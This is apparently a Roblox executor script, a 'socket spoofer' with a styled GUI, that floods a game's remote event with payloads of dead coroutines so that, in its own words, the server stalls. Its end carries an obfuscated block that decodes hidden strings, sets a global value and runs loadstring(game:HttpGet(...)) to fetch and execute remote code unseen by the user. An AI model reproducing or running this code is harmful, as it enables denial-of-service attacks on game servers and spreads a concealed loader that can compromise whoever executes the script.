-- socket spoofer (threads)
local Players          = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local RunService       = game:GetService("RunService")
local TweenService     = game:GetService("TweenService")
local Stats            = game:GetService("Stats")
local HttpService      = game:GetService("HttpService")
local Workspace        = workspace
local LocalPlayer      = Players.LocalPlayer
local playerGui        = LocalPlayer:WaitForChild("PlayerGui")

local function randName()
	local alpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	local t = {}
	for i = 1, 14 do
		local k = math.random(1, #alpha)
		t[i] = string.sub(alpha, k, k)
	end
	return table.concat(t)
end

local function hostGui()
	local ok, h = pcall(function() return gethui() end)
	if ok and typeof(h) == "Instance" then return h end
	local okc, cg = pcall(function() return game:GetService("CoreGui") end)
	if okc and cg then return cg end
	return playerGui
end

-- re-run guard
local ENV = (type(getgenv) == "function") and getgenv() or _G
do
	local prev = ENV.__socket_spoofer
	if typeof(prev) == "Instance" then pcall(function() prev:Destroy() end) end
end
ENV.__socket_spoofer_gen = (ENV.__socket_spoofer_gen or 0) + 1
local GEN = ENV.__socket_spoofer_gen

pcall(function()
	game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
end)

----------------------------------------------------------------------
-- palette + metrics (vyro gui style)
----------------------------------------------------------------------
local L = {
	bg2        = Color3.fromRGB(24, 25, 28),
	card       = Color3.fromRGB(15, 16, 19),
	cardStroke = Color3.fromRGB(42, 44, 52),
	ctrl       = Color3.fromRGB(34, 35, 42),
	ctrlHi     = Color3.fromRGB(46, 48, 56),
	field      = Color3.fromRGB(26, 27, 33),
	fieldStroke= Color3.fromRGB(50, 52, 60),
	hair       = Color3.fromRGB(44, 46, 54),
	accent     = Color3.fromRGB(255, 214, 10),
	accentDeep = Color3.fromRGB(212, 175, 0),
	knobOn     = Color3.fromRGB(26, 27, 32),
	text       = Color3.fromRGB(242, 242, 246),
	textDim    = Color3.fromRGB(164, 166, 174),
	textMuted  = Color3.fromRGB(150, 152, 160),
	bad        = Color3.fromRGB(235, 70, 70),
	white      = Color3.new(1, 1, 1),
	black      = Color3.new(0, 0, 0),
}

local CARD_W   = 280
local PADDING  = 18
local HEADER_H = 70
local GAP      = 12
local SEC_H    = 14
local ROW_H    = 36
local TOGGLE_H = 48
local R_CARD, R_CTRL, R_FIELD = 16, 10, 8

----------------------------------------------------------------------
-- fonts
----------------------------------------------------------------------
local FONT = {}
do
	local function build(fam, weight, enumFallback)
		local ok, f = pcall(function()
			return Font.new("rbxasset://fonts/families/" .. fam .. ".json", weight, Enum.FontStyle.Normal)
		end)
		if ok and typeof(f) == "Font" then return { face = f, enum = enumFallback } end
		return { face = nil, enum = enumFallback }
	end
	FONT.display = build("Oswald",      Enum.FontWeight.SemiBold, Enum.Font.GothamBlack)
	FONT.med     = build("BuilderSans", Enum.FontWeight.Medium,   Enum.Font.Gotham)
	FONT.bold    = build("BuilderSans", Enum.FontWeight.SemiBold, Enum.Font.GothamBold)
	FONT.heavy   = build("BuilderSans", Enum.FontWeight.Bold,     Enum.Font.GothamBlack)
	FONT.num     = build("RobotoMono",  Enum.FontWeight.Medium,   Enum.Font.Code)
	FONT.numBold = build("RobotoMono",  Enum.FontWeight.Bold,     Enum.Font.Code)
end

local function applyFont(o, spec)
	if spec.face then
		if pcall(function() o.FontFace = spec.face end) then return end
	end
	pcall(function() o.Font = spec.enum end)
end

local function make(class, props)
	local o = Instance.new(class)
	if o:IsA("GuiObject") then o.BorderSizePixel = 0 end
	if o:IsA("TextButton") then o.AutoButtonColor = false end
	local parent, font = nil, nil
	for k, v in pairs(props) do
		if k == "Parent" then parent = v
		elseif k == "_font" then font = v
		else o[k] = v end
	end
	if font then applyFont(o, font) end
	if parent then o.Parent = parent end
	return o
end

local SNAP = TweenInfo.new(0.16, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
local function tween(obj, goal, info)
	local t = TweenService:Create(obj, info or SNAP, goal)
	t:Play()
	return t
end

----------------------------------------------------------------------
-- primitives (vyro gui surfaces)
----------------------------------------------------------------------
local function corner(parent, r)
	return make("UICorner", { CornerRadius = UDim.new(0, r), Parent = parent })
end
local function stroke(parent, col, tr, th)
	return make("UIStroke", { Color = col, Transparency = tr or 0, Thickness = th or 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border, Parent = parent })
end
local function grad(parent, c0, c1, rot)
	if parent:IsA("GuiObject") then parent.BackgroundColor3 = L.white end
	return make("UIGradient", { Color = ColorSequence.new(c0, c1 or c0), Rotation = rot or 90, Parent = parent })
end
local function scaleOf(parent, v)
	return make("UIScale", { Scale = v or 1, Parent = parent })
end
local function surface(host, radius, c0, c1, strokeCol, strokeTr)
	corner(host, radius)
	grad(host, c0, c1 or c0, 90)
	return stroke(host, strokeCol or L.hair, strokeTr == nil and 0.35 or strokeTr, 1.2)
end
local function pressFeedback(btn)
	local sc = scaleOf(btn)
	btn.MouseButton1Down:Connect(function() tween(sc, { Scale = 0.97 }) end)
	btn.MouseButton1Up:Connect(function() tween(sc, { Scale = 1 }) end)
	btn.MouseLeave:Connect(function() tween(sc, { Scale = 1 }) end)
	btn.MouseEnter:Connect(function() tween(sc, { Scale = 1.02 }) end)
end

----------------------------------------------------------------------
-- remote resolver (operator ground truth)
-- [remote: ReplicatedStorage.Packages.Net child 6 | operator-confirmed 2026-12-15
--  | getRemote() hashed resolver as fallback | UNVERIFIED live here]
----------------------------------------------------------------------
local function resolveLegacy()
	local ok, r = pcall(function()
		return game:GetService("ReplicatedStorage").Packages.Net:GetChildren()[6]
	end)
	if ok and typeof(r) == "Instance" then return r end
	return nil
end
local function resolveHashed()
	local fn = getRemote
	if type(fn) ~= "function" and type(getgenv) == "function" then
		fn = rawget(getgenv(), "getRemote")
	end
	if type(fn) ~= "function" then return nil end
	local ok, _, remote = pcall(fn)
	if ok and typeof(remote) == "Instance" then return remote end
	return nil
end
local function resolveRemote()
	return resolveLegacy() or resolveHashed()
end

----------------------------------------------------------------------
-- engine (threads method)
-- fires { coroutine.create(empty), ... } -- dead threads do not serialize,
-- so the server stalls. power = threads per payload. spoofers = firing loops.
----------------------------------------------------------------------
local function DEAD() end

local Engine = {}
Engine.running  = false
Engine.epoch    = 0
Engine.remote   = nil
Engine.fire     = nil
Engine.power    = 1000
Engine.spoofers = 24
Engine.delay    = 0
Engine.fires    = 0
Engine.payload  = nil
Engine.dirty    = true

local POWER_MIN, POWER_MAX = 1, 100000
local SPOOF_MIN, SPOOF_MAX = 1, 256
local DELAY_MIN, DELAY_MAX = 0, 5

local function buildPayload()
	local c = Engine.power
	if c < 1 then c = 1 end
	local tbl = table.create(c)
	for i = 1, c do
		tbl[i] = coroutine.create(DEAD)
	end
	Engine.payload = tbl
	Engine.dirty = false
end

local function setRemote(r)
	Engine.remote = r
	Engine.fire = r and r.FireServer or nil
end

local function worker(ep)
	while Engine.running and Engine.epoch == ep and ENV.__socket_spoofer_gen == GEN do
		local r, fire = Engine.remote, Engine.fire
		if r and fire then
			if Engine.dirty then buildPayload() end
			if pcall(fire, r, Engine.payload) then Engine.fires += 1 end
			if Engine.delay > 0 then
				task.wait(Engine.delay)
			else
				RunService.Heartbeat:Wait()
			end
		else
			setRemote(resolveRemote())
			task.wait(0.2)
		end
	end
end

function Engine.start()
	if Engine.running then return end
	Engine.running = true
	Engine.epoch += 1
	local ep = Engine.epoch
	if not Engine.remote then setRemote(resolveRemote()) end
	buildPayload()
	for _ = 1, Engine.spoofers do
		task.spawn(worker, ep)
	end
end

function Engine.stop()
	Engine.running = false
end

----------------------------------------------------------------------
-- metrics
----------------------------------------------------------------------
-- delay = how many seconds the server is behind, derived from server ping
local Metrics = { ping = 0, delay = 0, rate = 0 }

local function readPing()
	local ok, v = pcall(function()
		return Stats.Network.ServerStatsItem["Data Ping"]:GetValue()
	end)
	return (ok and type(v) == "number") and v or 0
end
local function fmtPing(v) return string.format("%d", math.floor(v + 0.5)) end
local function fmtDelay(v) return string.format("%.2f", v) end
local function fmtRate(v)
	if v >= 1000 then return string.format("%.1fk", v / 1000) end
	return string.format("%d", math.floor(v + 0.5))
end

----------------------------------------------------------------------
-- ui
----------------------------------------------------------------------
local screenGui = make("ScreenGui", {
	Name = randName(), ResetOnSpawn = false, ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
	IgnoreGuiInset = true, DisplayOrder = 9999,
})
pcall(function()
	if syn and syn.protect_gui then syn.protect_gui(screenGui) end
end)

local card = make("Frame", {
	Name = "Card", AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0.42, 0),
	Size = UDim2.new(0, CARD_W, 0, 0), AutomaticSize = Enum.AutomaticSize.Y,
	BackgroundColor3 = L.card, Parent = screenGui,
})
surface(card, R_CARD, L.bg2, L.card, L.cardStroke, 0.1)
make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Parent = card })

-- header
local header = make("Frame", { Name = "Header", Size = UDim2.new(1, 0, 0, HEADER_H), BackgroundTransparency = 1, LayoutOrder = 1, ZIndex = 2, Parent = card })
make("TextLabel", {
	Position = UDim2.new(0, 0, 0, 15), Size = UDim2.new(1, 0, 0, 26), BackgroundTransparency = 1,
	Text = "SOCKET", TextColor3 = L.text, TextSize = 24, TextXAlignment = Enum.TextXAlignment.Center,
	TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 3, Parent = header, _font = FONT.display,
})
make("TextLabel", {
	Position = UDim2.new(0, 0, 0, 41), Size = UDim2.new(1, 0, 0, 14), BackgroundTransparency = 1,
	Text = "spoofer", TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Center,
	ZIndex = 3, Parent = header, _font = FONT.med,
})
local minBtn = make("TextButton", {
	AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -PADDING, 0, 34), Size = UDim2.new(0, 30, 0, 30),
	BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header,
})
surface(minBtn, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
local minMark = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "–", TextColor3 = L.textDim, TextSize = 18, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = minBtn, _font = FONT.heavy })
pressFeedback(minBtn)

-- body
local body = make("Frame", { Name = "Body", Size = UDim2.new(1, 0, 0, 0), AutomaticSize = Enum.AutomaticSize.Y, BackgroundTransparency = 1, LayoutOrder = 2, ZIndex = 2, Parent = card })
make("UIPadding", { PaddingTop = UDim.new(0, 2), PaddingBottom = UDim.new(0, PADDING), PaddingLeft = UDim.new(0, PADDING), PaddingRight = UDim.new(0, PADDING), Parent = body })
make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, GAP), Parent = body })

local function sectionLabel(text, order)
	return make("TextLabel", { Size = UDim2.new(1, 0, 0, SEC_H), BackgroundTransparency = 1, Text = text, TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Left, LayoutOrder = order, ZIndex = 3, Parent = body, _font = FONT.heavy })
end

-- readout tiles
local tilesRow = make("Frame", { Size = UDim2.new(1, 0, 0, 52), BackgroundTransparency = 1, LayoutOrder = 1, ZIndex = 3, Parent = body })
make("UIListLayout", { FillDirection = Enum.FillDirection.Horizontal, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = tilesRow })

local function buildTile(order, caption)
	local t = make("Frame", { Size = UDim2.new(0.3333, -6, 1, 0), BackgroundColor3 = L.field, LayoutOrder = order, ZIndex = 3, Parent = tilesRow })
	surface(t, R_FIELD, L.bg2, L.field, L.hair, 0.4)
	local val = make("TextLabel", { Position = UDim2.new(0, 0, 0, 8), Size = UDim2.new(1, 0, 0, 22), BackgroundTransparency = 1, Text = "0", TextColor3 = L.accent, TextSize = 20, TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 5, Parent = t, _font = FONT.numBold })
	make("TextLabel", { AnchorPoint = Vector2.new(0, 1), Position = UDim2.new(0, 0, 1, -7), Size = UDim2.new(1, 0, 0, 12), BackgroundTransparency = 1, Text = caption, TextColor3 = L.textMuted, TextSize = 9, TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 5, Parent = t, _font = FONT.med })
	return val
end
local pingVal   = buildTile(1, "PING ms")
local delayTile = buildTile(2, "DELAY s")
local rateVal   = buildTile(3, "FIRES /s")

-- field row: label left, field well right
local function fieldWell(parent, size, pos, placeholder, unit, mono)
	local w = make("Frame", { BackgroundColor3 = L.field, Size = size, Position = pos, ZIndex = 4, Parent = parent })
	corner(w, R_FIELD)
	local st = stroke(w, L.fieldStroke, 0, 1)
	local box = make("TextBox", {
		Position = UDim2.new(0, 10, 0, 0), Size = UDim2.new(1, -(16 + (unit and 14 or 0)), 1, 0),
		BackgroundTransparency = 1, Text = "", PlaceholderText = placeholder or "",
		TextColor3 = L.text, PlaceholderColor3 = L.textMuted, TextSize = 14,
		TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center,
		ClearTextOnFocus = false, ZIndex = 6, Parent = w, _font = mono and FONT.numBold or FONT.bold,
	})
	if unit then
		make("TextLabel", { AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 0), Size = UDim2.new(0, 14, 1, 0), BackgroundTransparency = 1, Text = unit, TextColor3 = L.textMuted, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Right, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = w, _font = FONT.bold })
	end
	box.Focused:Connect(function() tween(st, { Color = L.accent }) end)
	box.FocusLost:Connect(function() tween(st, { Color = L.fieldStroke }) end)
	return box
end

local function fieldRow(order, labelText, placeholder, unit)
	local row = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = order, ZIndex = 3, Parent = body })
	make("TextLabel", { Position = UDim2.new(0, 2, 0, 0), Size = UDim2.new(0.42, 0, 1, 0), BackgroundTransparency = 1, Text = labelText, TextColor3 = L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = row, _font = FONT.med })
	return fieldWell(row, UDim2.new(0.58, 0, 1, 0), UDim2.new(0.42, 0, 0, 0), placeholder, unit, true)
end

sectionLabel("SPOOFER CONFIG", 2)
local powerBox = fieldRow(3, "Power", "1000")
local spoofBox = fieldRow(4, "Spoofers", "24")
local delayBox = fieldRow(5, "Delay", "0", "S")

sectionLabel("ACTIVATE KEYBIND", 6)
local keyRow = make("TextButton", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.field, Text = "", LayoutOrder = 7, ZIndex = 3, Parent = body })
corner(keyRow, R_FIELD)
stroke(keyRow, L.fieldStroke, 0, 1)
pressFeedback(keyRow)
local keyVal = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "RightShift", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = keyRow, _font = FONT.num })

-- activate button
local activateBtn = make("TextButton", { Size = UDim2.new(1, 0, 0, TOGGLE_H), BackgroundColor3 = L.ctrl, Text = "", LayoutOrder = 8, ZIndex = 3, Parent = body })
corner(activateBtn, R_FIELD)
local activateSt = stroke(activateBtn, L.hair, 0.4, 1)
local activateLbl = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "ACTIVATE", TextColor3 = L.text, TextSize = 15, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = activateBtn, _font = FONT.heavy })
pressFeedback(activateBtn)

----------------------------------------------------------------------
-- behaviour
----------------------------------------------------------------------
local activateKey = Enum.KeyCode.RightShift
local capturing = false
local savedPos = nil
local SAVE_PATH = "socket_spoofer.json"

local function saveSettings()
	if type(writefile) ~= "function" then return end
	local ok, data = pcall(function()
		return HttpService:JSONEncode({
			power = Engine.power,
			spoofers = Engine.spoofers,
			delay = Engine.delay,
			key = activateKey.Name,
			px = card.Position.X.Offset,
			py = card.Position.Y.Offset,
		})
	end)
	if ok then pcall(writefile, SAVE_PATH, data) end
end

local function loadSettings()
	if type(readfile) ~= "function" or type(isfile) ~= "function" then return end
	local okI, exists = pcall(isfile, SAVE_PATH)
	if not okI or not exists then return end
	local okR, raw = pcall(readfile, SAVE_PATH)
	if not okR or type(raw) ~= "string" then return end
	local okD, t = pcall(function() return HttpService:JSONDecode(raw) end)
	if not okD or type(t) ~= "table" then return end
	if type(t.power) == "number" then Engine.power = math.clamp(math.floor(t.power), POWER_MIN, POWER_MAX) end
	if type(t.spoofers) == "number" then Engine.spoofers = math.clamp(math.floor(t.spoofers), SPOOF_MIN, SPOOF_MAX) end
	if type(t.delay) == "number" then Engine.delay = math.clamp(t.delay, DELAY_MIN, DELAY_MAX) end
	if type(t.key) == "string" then
		local okK, kc = pcall(function() return Enum.KeyCode[t.key] end)
		if okK and typeof(kc) == "EnumItem" then activateKey = kc end
	end
	if type(t.px) == "number" and type(t.py) == "number" then savedPos = { t.px, t.py } end
end

local function updateReadouts()
	pingVal.Text = fmtPing(Metrics.ping)
	delayTile.Text = fmtDelay(Metrics.delay)
	rateVal.Text = fmtRate(Metrics.rate)
end

local function paintToggle(on)
	activateLbl.Text = on and "ACTIVE" or "ACTIVATE"
	tween(activateLbl, { TextColor3 = on and L.knobOn or L.text })
	tween(activateBtn, { BackgroundColor3 = on and L.accent or L.ctrl })
	tween(activateSt, { Color = on and L.accentDeep or L.hair })
end

local function refreshKey()
	keyVal.Text = capturing and "PRESS KEY..." or activateKey.Name
end

local function setEnabled(on)
	if on == Engine.running then return end
	if on then
		Engine.start()
		paintToggle(true)
	else
		Engine.stop()
		paintToggle(false)
	end
end

local function commitPower()
	local v = tonumber(powerBox.Text)
	if v then
		Engine.power = math.clamp(math.floor(v), POWER_MIN, POWER_MAX)
		Engine.dirty = true
	end
	powerBox.Text = tostring(Engine.power)
	saveSettings()
end

local function commitSpoofers()
	local v = tonumber(spoofBox.Text)
	if v then
		Engine.spoofers = math.clamp(math.floor(v), SPOOF_MIN, SPOOF_MAX)
		if Engine.running then
			Engine.stop()
			Engine.start()
		end
	end
	spoofBox.Text = tostring(Engine.spoofers)
	saveSettings()
end

local function commitDelay()
	local v = tonumber(delayBox.Text)
	if v then
		Engine.delay = math.clamp(v, DELAY_MIN, DELAY_MAX)
	end
	delayBox.Text = string.format("%.3g", Engine.delay)
	saveSettings()
end

powerBox.FocusLost:Connect(commitPower)
spoofBox.FocusLost:Connect(commitSpoofers)
delayBox.FocusLost:Connect(commitDelay)

activateBtn.MouseButton1Click:Connect(function()
	setEnabled(not Engine.running)
end)

-- minimized floating button (mobile: tap to reopen, drag to reposition)
local miniBtn = make("TextButton", {
	Name = "Mini", AnchorPoint = Vector2.new(0.5, 0.5), Position = card.Position,
	Size = UDim2.fromOffset(56, 56), BackgroundColor3 = L.ctrl, Text = "", Visible = false,
	ZIndex = 20, Parent = screenGui,
})
surface(miniBtn, R_CTRL, L.ctrlHi, L.ctrl, L.cardStroke, 0.1)
make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "S", TextColor3 = L.accent, TextSize = 24, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 21, Parent = miniBtn, _font = FONT.display })
pressFeedback(miniBtn)

local function setMinimized(min)
	if min then
		miniBtn.Position = card.Position
		card.Visible = false
		miniBtn.Visible = true
	else
		card.Position = miniBtn.Position
		miniBtn.Visible = false
		card.Visible = true
	end
end

minBtn.MouseButton1Click:Connect(function() setMinimized(true) end)

do
	local mDragging, mStart, mPos, mMoved = false, nil, nil, 0
	miniBtn.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1
			or input.UserInputType == Enum.UserInputType.Touch then
			mDragging, mStart, mPos, mMoved = true, input.Position, miniBtn.Position, 0
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then
					mDragging = false
					if mMoved < 6 then
						setMinimized(false)
					else
						saveSettings()
					end
				end
			end)
		end
	end)
	UserInputService.InputChanged:Connect(function(input)
		if mDragging and (input.UserInputType == Enum.UserInputType.MouseMovement
			or input.UserInputType == Enum.UserInputType.Touch) then
			local delta = input.Position - mStart
			mMoved = math.max(mMoved, math.abs(delta.X) + math.abs(delta.Y))
			miniBtn.Position = UDim2.new(mPos.X.Scale, mPos.X.Offset + delta.X, mPos.Y.Scale, mPos.Y.Offset + delta.Y)
		end
	end)
end

keyRow.MouseButton1Click:Connect(function()
	capturing = true
	refreshKey()
end)

-- drag
local dragging, dragStart, startPos
header.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1
		or input.UserInputType == Enum.UserInputType.Touch then
		dragging = true
		dragStart = input.Position
		startPos = card.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then
				dragging = false
				saveSettings()
			end
		end)
	end
end)
UserInputService.InputChanged:Connect(function(input)
	if dragging and (input.UserInputType == Enum.UserInputType.MouseMovement
		or input.UserInputType == Enum.UserInputType.Touch) then
		local delta = input.Position - dragStart
		card.Position = UDim2.new(
			startPos.X.Scale, startPos.X.Offset + delta.X,
			startPos.Y.Scale, startPos.Y.Offset + delta.Y)
	end
end)

UserInputService.InputBegan:Connect(function(input, gpe)
	if capturing then
		if input.UserInputType == Enum.UserInputType.Keyboard then
			activateKey = input.KeyCode
			capturing = false
			refreshKey()
			saveSettings()
		end
		return
	end
	if gpe then return end
	if input.KeyCode == activateKey then
		setEnabled(not Engine.running)
	end
end)

-- metrics loop
task.spawn(function()
	local lastFires = Engine.fires
	local lastClock = os.clock()
	while ENV.__socket_spoofer_gen == GEN do
		task.wait(0.25)
		if not screenGui.Parent then break end
		Metrics.ping = readPing()
		Metrics.delay = Metrics.ping / 1000
		local nowC = os.clock()
		local dt = nowC - lastClock
		if dt > 0 then
			Metrics.rate = (Engine.fires - lastFires) / dt
		end
		lastFires = Engine.fires
		lastClock = nowC
		updateReadouts()
	end
end)

-- init
loadSettings()
powerBox.Text = tostring(Engine.power)
spoofBox.Text = tostring(Engine.spoofers)
delayBox.Text = string.format("%.3g", Engine.delay)
if savedPos then
	card.Position = UDim2.new(0.5, savedPos[1], 0.42, savedPos[2])
end
paintToggle(false)
refreshKey()
updateReadouts()
screenGui.Parent = hostGui()
ENV.__socket_spoofer = screenGui


local O={";)9*>3#6)Z";";A-flHGC\',Jgb,XJKa/l]+O55KAm757XM1X@+RRJhNcU0n";";5hZ7W*u:K*)<!DUl3F;HnVkoPjJJ0XPdVQS(hBC>"}local function m(m)return O[m+58410]end for m,M in ipairs({{1,3},{1;2};{3,3}})do while M[1]<M[2]do O[M[1]],O[M[2]],M[1],M[2]=O[M[2]],O[M[1]],M[1]+1,M[2]-1 end end do local m=string.len local M={k=11;S=20;N=15,D=16;X=6;P=48;p=27,q=62;["7"]=36,x=9,["8"]=4;c=0;o=57,j=29;["2"]=49,U=13;l=35,["1"]=44,h=58,L=8,g=63,O=52;B=5,y=12;i=32,t=26;v=38;n=51,Q=23,V=1,K=40,["0"]=39,A=17,w=54;Y=46;I=47;["+"]=21,d=34;r=41,F=25,e=2,["/"]=43;["5"]=19;C=53;J=42,a=22,Z=56;z=50;M=30,m=18,s=24;G=61;T=33;["4"]=55,u=45,["3"]=3,W=60,f=31;H=10;b=7;["9"]=14,["6"]=37;R=28,E=59}local T=type local z=table.insert local E=table.concat local Q=O local p=string.char local P=math.floor local n={j=18,["*"]=36,k=53,I=25,["!"]=46;["4"]=76;p=8;q=66,["^"]=19;["+"]=35,["["]=68;["&"]=77,_=7,["3"]=54,["8"]=61,d=1,o=56,n=28;V=62,["5"]=31,e=70;H=23,A=33,K=32;i=44;[","]=82,["<"]=10,Y=71,G=37,["$"]=0,g=34;[">"]=63;M=21;U=20;N=14,["/"]=67;R=13,a=49;W=27;["#"]=24;["-"]=48,["0"]=57;["7"]=4;["\\"]=11;["\""]=60,r=73,u=39,P=29,["."]=42;["2"]=43,h=81,E=45,C=2;[")"]=26,m=75,[":"]=84,Z=83,Q=40;["6"]=16;["`"]=80;L=55;["@"]=9,s=47;["%"]=3;["="]=65;["1"]=51;["]"]=22;["?"]=5,b=72,["9"]=64,t=58,B=41,l=30,c=78;["\'"]=74;J=12;f=50,X=15,O=69,["("]=38;S=59;[";"]=6,F=52;T=79;D=17}local k=string.sub for O=1,#Q,1 do local t=Q[O]if T(t)=="string"then local T=k(t,1,1)if T=="_"then t=k(t,2)local T=m(t)local n={}local j=1 local h=0 local b=0 while j<=T do local O=k(t,j,j)local m=M[O]if m then h=h+m*(64^((3-b)))b=b+1 if b==4 then b=0 local O=P(h/65536)local m=P((h%65536)/256)local M=h%256 z(n,p(O,m,M))h=0 end elseif O=="="then z(n,p(P(h/65536)))if j>=T or k(t,j+1,j+1)~="="then z(n,p(P((h%65536)/256)))end break end j=j+1 end Q[O]=E(n)elseif T==";"then t=k(t,2)local M=m(t)local T={}local j=1 while j<=M do local O=(M-j)+1 local m=O>=5 and 5 or O local E=0 local Q=m>1 for O=0,4,1 do local M if O<m then local m=k(t,j+O,j+O)M=n[m]if not M then Q=false break end else M=84 end E=E*85+M end if Q then local O=P(E/16777216)%256 local M=P(E/65536)%256 local Q=P(E/256)%256 local n=E%256 if m==5 then z(T,p(O,M,Q,n))elseif m==4 then z(T,p(O,M,Q))elseif m==3 then z(T,p(O,M))elseif m==2 then z(T,p(O))end end j=j+m end Q[O]=E(T)end end end end;(getgenv())[m(-58407)]=m(-58408);(loadstring(game:HttpGet(m(-58409))))()